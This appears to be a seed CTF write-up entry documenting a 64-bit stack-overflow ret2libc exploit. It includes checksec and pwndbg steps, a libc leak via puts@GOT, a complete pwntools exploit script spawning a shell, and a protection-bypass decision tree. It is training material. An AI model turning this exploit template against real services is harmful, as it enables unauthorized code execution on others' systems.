# [Seed] CTF Pwn — x64 Stack Overflow + ROP Chain to Call system

## Scenario category
CTF / binary exploitation

## Objective overview
A 64-bit ELF with an out-of-bounds write via `read()` into a stack buffer. The local binary has NX (non-executable stack) but no PIE and no stack canary. Use ROP gadgets to call the libc `system("/bin/sh")` and get a shell.

## Full execution chain

1. Basic reconnaissance
   ```bash
   file vuln          # ELF 64-bit, dynamically linked, not stripped
   checksec vuln      # NX enabled, No PIE, No Canary, Partial RELRO
   strings vuln | grep -i 'flag\|/bin/sh\|system'
   ```
2. Look at main in IDA / Ghidra → find `read(0, buf, 0x100)` but `buf` is only 0x40 bytes
3. Compute the overflow offset
   ```bash
   pwndbg> cyclic 200
   # feed it to the target program, then check RSP after the crash
   pwndbg> cyclic -l 0x6161616c
   # offset = 72
   ```
4. Since there is no PIE, the PLT and GOT are at fixed addresses
5. Stage 1 (no libc information): leak the contents of `puts@GOT` to compute the libc base
   ```python
   payload  = b'A' * 72
   payload += p64(POP_RDI)
   payload += p64(elf.got['puts'])
   payload += p64(elf.plt['puts'])
   payload += p64(elf.symbols['main'])     # return to main for a second round
   ```
6. Receive the puts output and identify the libc version (look it up with libc-database)
7. Stage 2: build system("/bin/sh")
   ```python
   payload  = b'A' * 72
   payload += p64(POP_RDI) + p64(libc_base + libc.search(b'/bin/sh').next())
   payload += p64(libc_base + libc.symbols['system'])
   ```
8. Get a shell → cat flag

## Pitfalls encountered

| Problem | Cause | Solution | Time spent |
|------|------|---------|------|
| The program crashes instead of getting a shell after the ROP call to system | the stack is not 16-byte aligned (Ubuntu 18.04+ is strict about movaps) | insert a ret gadget before system as padding | 30min |
| Works locally but not against the remote | the libc versions do not match | leak one function address via puts → use libc-database to find the exact version | 40min |
| pwntools recv hangs | the program output used setbuf(NULL) but stderr buffering was not disabled remotely | synchronize precisely with sendlineafter / recvuntil | 15min |
| SIGPIPE as soon as the remote is hit | the stage-2 payload still uses the io object from the previous round | after `process` / `remote`, the io must reuse the same connection; once the main process dies it is over | 20min |
| ROPgadget prints too much | the tool lists all gadgets by default | filter with `ROPgadget --binary vuln --only "pop\|ret"` | 5min |

## Toolchain findings

- **pwntools** is the de facto standard for writing exploits in Python (`from pwn import *`)
- **pwndbg** is 10x better than stock GDB (ships with cyclic / vmmap / heap commands)
- **ROPgadget** vs **ropper**: ropper's output is friendlier and supports searching syscall chains
- **libc-database** matches the exact libc version from a single leaked libc function address
- **one_gadget** finds a libc gadget that directly execve("/bin/sh"), shorter than a manual ROP chain

## Key code/commands

Complete exploit template:

```python
#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./vuln')
libc = ELF('./libc.so.6')

POP_RDI = 0x401243   # ROPgadget --binary vuln | grep "pop rdi"
RET     = 0x40101a   # for stack alignment

def exp():
    io = remote('chal.example.com', 31337)
    # io = process('./vuln')

    # Stage 1: leak puts@GOT
    payload  = b'A' * 72
    payload += p64(POP_RDI) + p64(elf.got['puts'])
    payload += p64(elf.plt['puts'])
    payload += p64(elf.symbols['main'])

    io.sendlineafter(b'> ', payload)
    leak = u64(io.recvline().strip().ljust(8, b'\x00'))
    libc.address = leak - libc.symbols['puts']
    log.success(f'libc base = {hex(libc.address)}')

    # Stage 2: system('/bin/sh')
    bin_sh = next(libc.search(b'/bin/sh'))
    payload  = b'A' * 72
    payload += p64(RET)             # 16-byte stack alignment
    payload += p64(POP_RDI) + p64(bin_sh)
    payload += p64(libc.symbols['system'])

    io.sendlineafter(b'> ', payload)
    io.interactive()

if __name__ == '__main__':
    exp()
```

## Improvement suggestions for this package

- `competition-reverse-pwn` in CTF-Sandbox-Orchestrator should add `pwn-rop-cheatsheet.md` and turn this flow into a template
- Add pwntools / pwndbg / one_gadget to the bootstrap manifest

## Reusable patterns/script snippets

**ROP exploitation decision tree**:

```text
checksec → check protections
├── No NX → shellcode directly (the old-school approach)
├── NX + no PIE → the classic ret2libc
├── NX + PIE + no Canary → leak the PIE base first → ret2libc
├── Canary present → find a way to leak the Canary first (format string / off-by-one)
└── Full RELRO + Canary + PIE → high difficulty; common techniques: fork without re-randomizing ASLR / __libc_start_main / SROP
```

**libc leak → exploitation standard two-stage payload**:

```text
Stage 1: leak puts@GOT → compute libc base → return to main
Stage 2: pop rdi; "/bin/sh"; ret; system
```

## Evolution actions
- [ ] Add a pwn quick reference page to the CTF orchestrator
- [ ] Add pwntools / pwndbg / one_gadget to bootstrap-manifest
- [ ] Reference this case from reverse-engineering/tools-dynamic.md

## Environment info
- Kali 2026.x / Ubuntu 22.04
- pwntools 4.x, pwndbg latest, ROPgadget 7.x
- libc versions: glibc 2.31 / 2.35 (common in CTFs)
- Target architecture: x86_64

## Redaction requirements
This entry is seed data, written based on public CTF technical patterns, and does not involve any real challenge or closed-source system.
